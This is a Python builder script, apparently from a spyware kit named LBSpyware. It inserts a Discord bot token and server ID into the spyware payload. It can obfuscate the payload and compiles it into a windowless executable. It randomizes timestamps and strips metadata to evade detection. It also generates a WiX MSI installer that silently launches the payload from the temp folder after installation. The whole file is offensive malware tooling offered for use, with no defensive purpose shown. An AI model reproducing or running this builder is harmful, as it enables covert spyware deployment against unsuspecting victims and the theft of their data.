import os
import shutil
import subprocess
from pystyle import Colors, Write
from banner.print_deintro import print_deintro
from banner.print_intro import print_intro
from banner.ui import ui 
from func.editar_linhas import editar_linhas
from func.obfuscate_script import obfuscate_script
from func.randomize_datetime import randomize_datetime
from func.dotnet import dotnet
from func.RemoveMetaData import RemoveMeta

# -======================== Diretorios
diretorio_atual = os.getcwd()
script_directory = os.path.join(diretorio_atual, "scripts")
script_path = os.path.join(script_directory, "LBSpyware.pyw")
version_Navegation = os.path.join(diretorio_atual, 'versionfile')
version_path = os.path.join(version_Navegation, "version.txt")
manifest_directory = os.path.join(diretorio_atual, "manifest")
manifest_path = os.path.join(version_Navegation, "manifest.xml")
stub_path = os.path.join(diretorio_atual, 'stub')
OBF_directory = os.path.join(diretorio_atual, "OBF")
OBF_script = os.path.join(diretorio_atual, OBF_directory, 'OBF.py')
OBF_LBS_script = os.path.join(diretorio_atual, stub_path, 'stub.py')
build_directory = os.path.join(diretorio_atual, 'build')
dist_directory = os.path.join(diretorio_atual, 'dist')
wxs_directory = os.path.join(diretorio_atual, 'app')
wxs_script = os.path.join(diretorio_atual, wxs_directory, 'appwxs.wxs')
wsi_directory = os.path.join(diretorio_atual, 'appwxs.msi')
app_path = os.path.join(diretorio_atual, 'app')
app_msi_path = os.path.join(app_path, 'appwxs.msi')
app_wixpdb_path = os.path.join(app_path, 'appwxs.wixpdb')
msi_path = os.path.join(diretorio_atual, dist_directory, 'MSI')
appwxs_wixpdb_directory = os.path.join(diretorio_atual, 'appwxs.wixpdb')
wxs_script_create_path = os.path.join(diretorio_atual, 'appwxs.wxs')



novo_tempo_modificacao = randomize_datetime()
version = "3.11.7"
guid = '941e1cc4-7f28-40b5-830a-9b48229d75a5'
name = "appwxs"
silentArgs = "/VERYSILENT /NORESTART /SUPPRESSMSGBOXES /MERGETASKS=!runcode"

def generate_wxs_file(name, exe, path, silentArgs):
    wxs_content = f"""<?xml version="1.0" encoding="UTF-8"?>
<Wix xmlns="http://wixtoolset.org/schemas/v4/wxs">
    <?define name = "{name}"?>
    <?define exe = "{exe}"?>
    <?define path = "{path}"?>
    <?define silentArgs = "{silentArgs}"?>
    <?define version = "{version}"?>
    <?define publisher = "LBS"?>
    <?define guid = "{guid}"?>

    <Fragment>
        <UIRef Id="WixUI_Mondo" />
        <Property Id="WIXUI_INSTALLDIR" Value="INSTALLLOCATION" />
    </Fragment>

    <Package Name="$(var.name)" Manufacturer="$(var.publisher)" Version="$(var.version)"
            UpgradeCode="$(var.guid)" Scope="perMachine">
        <Media Id="1" Cabinet="setup.cab" EmbedCab="yes" />

        <Feature Id="InstallFeature" Title="Install Feature">
            <ComponentRef Id="file" />
        </Feature>

        <CustomAction Id="run_exe" Return="asyncWait" Execute="commit"
                ExeCommand="$(var.silentArgs)" HideTarget="yes" Impersonate="no"
                FileRef="executable" />

        <InstallExecuteSequence>
            <Custom Action="run_exe" After="InstallFiles"
                    Condition="NOT Installed AND NOT REMOVE" />
        </InstallExecuteSequence>

        <StandardDirectory Id="TempFolder">
            <Directory Id="INSTALLLOCATION" Name="$(var.guid)">
                <Component Id="file" DiskId="1">
                    <File Id="executable" Name="$(var.exe)"
                            Source="$(var.path)\$(var.exe)" />
                </Component>
            </Directory>
        </StandardDirectory>
    </Package>
</Wix>
"""
    return wxs_content


def main():
    ui()

    token = input(f"{Colors.red}[{Colors.white}?{Colors.red}] TOKEN bot\n{Colors.light_gray}-> ")     
    id_server = input(f"{Colors.red}[{Colors.white}?{Colors.red}] ID servidor\n{Colors.light_gray}-> ")
    linha_86 = f'guild_id = "{id_server}"'
    linha_87 = f'token = "{token}"'

    editar_linhas(script_path, "guild_id", linha_86)
    editar_linhas(script_path, "token", linha_87)

    nome_exe = input(f"{Colors.red}[{Colors.light_gray}?{Colors.red}] Nome do arquivo executável (sem extensão):{Colors.reset}\n{Colors.light_gray}-> ").strip() or "LBSpyware"

    wxs_content = generate_wxs_file(name, nome_exe + ".exe", dist_directory, silentArgs)
    with open("appwxs.wxs", "w", encoding="utf-8") as f:
        f.write(wxs_content)
        if os.path.exists(wxs_script):
            os.remove(wxs_script)
    shutil.move(wxs_script_create_path, wxs_directory)

    default_icon_path = r"./assets/alban.ico"
    add_icon = input(f"{Colors.red}[{Colors.light_gray}?{Colors.red}] Deseja adicionar um ícone ao executável? (y/n){Colors.reset}\n{Colors.light_gray}-> ").strip().lower()

    if add_icon == 'y':
        ico_path = input(f"{Colors.red}[{Colors.light_gray}C:\{Colors.red}] Caminho do .ico:{Colors.reset}\n-> ").strip()
        if not os.path.exists(ico_path) or not ico_path.endswith('.ico'):
            Write.Print(f"[!] Caminho de ícone inválido.\n", Colors.red_to_blue, interval=0.001)
            return
    else:
        ico_path = default_icon_path

    icon_option = ['--icon=' + ico_path]

    obf = input(f'{Colors.red}[{Colors.white}?{Colors.red}] Deseja OBFuscar o executavel? (y/n)\n{Colors.reset}-> ')

    if obf == 'y':
        Write.Print(f"[!] OBFuscando LBSpyware.pyw\n", Colors.red_to_blue, interval=0.001)
        obfuscate_script()
        Write.Print(f"[+] LBSpywre.pyw OBFuscado Com Exito!\n", Colors.red_to_green, interval=0.001)
        
        compile_script(nome_exe, icon_option, OBF_LBS_script)
        manage_msi(nome_exe)
        Write.Print(f"[!] Apagando Script OBFuscado\n", Colors.red_to_blue, interval=0.001)
        os.remove(OBF_LBS_script)
        Write.Print(f"[+] Script OBFuscado Apagado!\n", Colors.red_to_green, interval=0.001)
    else:
        compile_script(nome_exe, icon_option, script_path)
        manage_msi(nome_exe)

    subprocess.run(['start', 'dist'], shell=True)
    print_deintro()

def compile_script(nome_exe, icon_option, script):
    upx_compression = input(f'{Colors.red}[{Colors.white}i{Colors.red}] Isso deixa o executavel mais detectavel, e deixa o executavel menos pesado\n{Colors.red}[{Colors.white}?{Colors.red}] Deseja compactar com UPX? (y/n)\n{Colors.reset}-> ')

    pyinstaller_args = [
        'pyinstaller', '--onefile', '--noconsole', '--clean', '--noconfirm',
        '--optimize', '2', f'--version-file={version_path}', '--codesign-identity', 'lalaio1',
        '--hidden-import=Cryptodome', '-n', nome_exe
    ] + icon_option + [script]

    if upx_compression == 'y':
        pyinstaller_args.insert(3, '--upx-dir')
        pyinstaller_args.insert(4, 'UPX')

    subprocess.run(pyinstaller_args)
    Write.Print(f"[+] Compilação concluída com sucesso!\n", Colors.red_to_green, interval=0.001)
    Write.Print(f"[+] Modificando data de modificação\n", Colors.red_to_blue, interval=0.001)
    os.utime(os.path.join(dist_directory, f'{nome_exe}.exe'), (novo_tempo_modificacao, novo_tempo_modificacao))
    Write.Print(f"[+] Data modificada!\n", Colors.red_to_green, interval=0.001)
    
    builtFile = os.path.join(dist_directory, f'{nome_exe}.exe')
    RemoveMeta(builtFile)

def manage_msi(nome_exe):
    msipergunta = input(f"{Colors.red}[{Colors.white}?{Colors.red}] Deseja converter o .exe para .msi? (y/n)\n{Colors.reset}-> ")
    if msipergunta == 'y':
        dotnet()
        Write.Print(f'[!] Criando MSI\n', Colors.red_to_blue, interval=0.001)
        subprocess.run(['wix', 'build', '--arch', 'x86', 'appwxs.wxs'])
        if os.path.exists(app_msi_path):
            shutil.move(app_msi_path, msi_path)
            shutil.move(app_wixpdb_path, msi_path)
            shutil.move(wxs_script_create_path, msi_path)
        shutil.rmtree(app_path)
        Write.Print(f"[+] Criado .msi com sucesso!\n", Colors.red_to_green, interval=0.001)
        Write.Print(f"[!] Modificando data de modificação\n", Colors.red_to_blue, interval=0.001)
        os.utime(os.path.join(msi_path, f'{name}.msi'), (novo_tempo_modificacao, novo_tempo_modificacao))
        Write.Print(f"[+] Data modificada!\n", Colors.red_to_green, interval=0.001)





if __name__ == "__main__":
    main()
